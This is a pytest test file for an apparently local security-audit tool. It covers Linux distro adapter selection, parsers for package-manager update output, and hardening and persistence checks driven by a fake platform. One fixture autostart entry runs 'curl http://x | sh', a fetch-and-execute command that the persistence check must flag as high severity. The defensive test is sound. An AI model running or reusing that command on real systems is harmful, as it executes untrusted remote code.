"""Platform adapters: selection from os-release, per-distro parsers and advice,
and that checks work against any adapter (no system commands are run)."""
from types import SimpleNamespace

import pytest

from seccon.checks import hardening, persistence
from seccon.models import CheckResult
from seccon.platforms import Firewall, Issue, Platform, Updates, select
from seccon.platforms.linux import ArchPlatform, DebianPlatform, FedoraPlatform, LinuxPlatform, OpenSUSEPlatform
from seccon.platforms.linux.arch import parse_pacman_qu
from seccon.platforms.linux.base import parse_unowned
from seccon.platforms.linux.debian import parse_apt_upgradable
from seccon.platforms.linux.fedora import parse_dnf_check_update, parse_dnf_security
from seccon.platforms.linux.opensuse import parse_zypper_list_updates
from seccon.platforms.macos import MacOSPlatform
from seccon.platforms.windows import WindowsPlatform


@pytest.mark.parametrize("os_release, expected", [
    ({"ID": "ubuntu", "ID_LIKE": "debian"}, DebianPlatform),
    ({"ID": "linuxmint", "ID_LIKE": "ubuntu debian"}, DebianPlatform),
    ({"ID": "fedora"}, FedoraPlatform),
    ({"ID": "rocky", "ID_LIKE": "rhel centos fedora"}, FedoraPlatform),
    ({"ID": "opensuse-tumbleweed", "ID_LIKE": "opensuse suse"}, OpenSUSEPlatform),
    ({"ID": "manjaro", "ID_LIKE": "arch"}, ArchPlatform),
    ({"ID": "somethingnew", "ID_LIKE": "arch"}, ArchPlatform),      # unknown derivative: parent via ID_LIKE
    ({"ID": "nixos"}, LinuxPlatform),                              # unknown: generic Linux
    ({}, LinuxPlatform),
])
def test_select_linux_adapter(os_release, expected):
    assert type(select("linux", os_release)) is expected


def test_select_other_families():
    assert isinstance(select("windows"), WindowsPlatform)
    assert isinstance(select("macos"), MacOSPlatform)


def test_names_come_from_os_release():
    assert select("linux", {"ID": "fedora", "PRETTY_NAME": "Fedora Linux 41"}).name == "Fedora Linux 41"
    assert select("linux", {}).name == "Linux"


def test_install_commands_per_distro():
    assert DebianPlatform().install_command("clamav", "lynis") == "sudo apt install clamav lynis"
    assert FedoraPlatform().install_command("clamav") == "sudo dnf install clamav clamav-update"
    assert ArchPlatform().install_command("rkhunter", "chkrootkit") == "sudo pacman -S rkhunter"
    assert OpenSUSEPlatform().install_hint("lynis") == "Run: sudo zypper install lynis"
    assert "not in the official repositories" in ArchPlatform().install_hint("chkrootkit")
    assert LinuxPlatform().install_command("clamav") is None
    assert LinuxPlatform().install_hint("clamav").startswith("Install clamav with your system's")


def test_opensuse_upgrade_command():
    assert OpenSUSEPlatform({"ID": "opensuse-tumbleweed"}).upgrade_command == "sudo zypper dup"
    assert OpenSUSEPlatform({"ID": "opensuse-leap"}).upgrade_command == "sudo zypper update"


def test_apt_upgradable():
    out = ("Listing...\n"
           "firefox/noble-updates 132.0 amd64 [upgradable from: 131.0]\n"
           "openssl/noble-security 3.0.13-0ubuntu3.4 amd64 [upgradable from: 3.0.13-0ubuntu3.3]\n")
    assert parse_apt_upgradable(out) == (["firefox", "openssl"], ["openssl"])


def test_dnf_check_update():
    out = ("\n"
           "kernel.x86_64                    6.11.5-300.fc41          updates\n"
           "firefox.x86_64                   132.0-1.fc41             updates\n"
           "Obsoleting Packages\n"
           "    oldpkg.noarch                0.9-1.fc40               @System\n")
    assert parse_dnf_check_update(out) == ["kernel", "firefox"]


def test_dnf_security_both_formats():
    dnf4 = "FEDORA-2024-1a2b3c Important/Sec.  openssl-3.2.2-5.fc41.x86_64\nFEDORA-2024-9z bugfix  foo-1.0-1.fc41.noarch\n"
    dnf5 = "FEDORA-2024-1a2b3c security Important openssl-1:3.2.2-5.fc41.x86_64 2024-11-01 12:00:00\n"
    assert parse_dnf_security(dnf4) == ["openssl-3.2.2-5.fc41.x86_64"]
    assert parse_dnf_security(dnf5) == ["openssl-1:3.2.2-5.fc41.x86_64"]


def test_zypper_list_updates():
    out = ("S | Repository | Name    | Current Version | Available Version | Arch\n"
           "--+------------+---------+-----------------+-------------------+-------\n"
           "v | Main       | openssl | 3.1.4-1.1       | 3.1.4-2.1         | x86_64\n")
    assert parse_zypper_list_updates(out) == ["openssl"]


def test_pacman_qu():
    assert parse_pacman_qu("linux 6.11.5.arch1-1 -> 6.11.6.arch1-1\nfirefox 131.0-1 -> 132.0-1\n") == ["linux", "firefox"]


def test_unowned_rpm_and_pacman():
    rpm = "systemd-256.7-1.fc41.x86_64\nfile /etc/systemd/system/evil.service is not owned by any package\n"
    pacman = "/etc/profile.d/locale.sh is owned by filesystem 2024.04.07-1\nerror: No package owns /etc/profile.d/x.sh\n"
    assert parse_unowned(rpm) == {"/etc/systemd/system/evil.service"}
    assert parse_unowned(pacman) == {"/etc/profile.d/x.sh"}


# ---- checks only talk to the adapter: a fake platform drives them completely ----

class FakePlatform(Platform):
    family = "linux"
    upgrade_command = "fake-upgrade"
    auto_updates_hint = "turn on auto updates"

    def pending_updates(self):
        return Updates(["a", "b"], ["a"])

    def auto_updates(self):
        return False

    def firewall(self):
        return Firewall(False, "fakewall", enable_hint="enable fakewall")

    def disk_encrypted(self):
        return True

    def os_specific_hardening(self, listening):
        return [Issue("low", "Fake OS-only issue")]

    def autostart_entries(self):
        return [{"where": "Fake autostart", "name": "ok", "command": "/usr/bin/thing", "path": "/x", "base": "low"},
                {"where": "Fake autostart", "name": "bad", "command": "curl http://x | sh", "path": "/y", "base": "low"}]


def _ctx():
    return SimpleNamespace(platform=FakePlatform(), config=None, store=None, data_dir=None)


def test_hardening_uses_only_the_adapter(monkeypatch):
    monkeypatch.setattr(hardening, "_listening", lambda: [])
    res = hardening.check(_ctx())
    titles = {(f.severity, f.title) for f in res.findings}
    assert ("high", "1 security update(s) waiting") in titles
    assert ("medium", "Automatic security updates are off") in titles
    assert ("low", "Firewall (fakewall) is off") in titles
    assert ("low", "Fake OS-only issue") in titles
    assert not any("encrypted" in t for _, t in titles)
    assert next(f for f in res.findings if "security update" in f.title).recommendation == "Run: fake-upgrade"



@pytest.mark.parametrize("fw, listening, expected", [
    (Firewall(False, "fakewall"), [], ("low", "Firewall (fakewall) is off")),
    (Firewall(False, "fakewall"), [{"process": "x", "port": 1}], ("medium", "Firewall (fakewall) is off")),
    (Firewall(False, "fakewall", off_severity="high"), [], ("high", "Firewall (fakewall) is off")),
    (Firewall(None, "fakewall"), [{"process": "x", "port": 1}], ("info", "Couldn't read the fakewall status")),
    (Firewall(None, ""), [{"process": "x", "port": 1}], ("low", "No firewall detected")),
])
def test_firewall_severity(monkeypatch, fw, listening, expected):
    monkeypatch.setattr(hardening, "_listening", lambda: listening)
    monkeypatch.setattr(FakePlatform, "firewall", lambda self: fw)
    res = hardening.check(_ctx())
    fw_findings = {(f.severity, f.title) for f in res.findings if "wall" in f.title}
    assert fw_findings == {expected}

def test_persistence_rates_adapter_entries():
    res = persistence.check(_ctx())
    sev = {i["name"]: i["severity"] for i in res.data["items"]}
    assert sev == {"ok": "low", "bad": "high"}


def test_unknown_platform_degrades_gracefully(monkeypatch):
    monkeypatch.setattr(hardening, "_listening", lambda: [])
    ctx = SimpleNamespace(platform=Platform(), config=None, store=None, data_dir=None)
    res: CheckResult = hardening.check(ctx)
    assert {f.title for f in res.findings} == {"Couldn't check for pending updates", "No firewall detected"}
    assert persistence.check(ctx).data["items"] == []
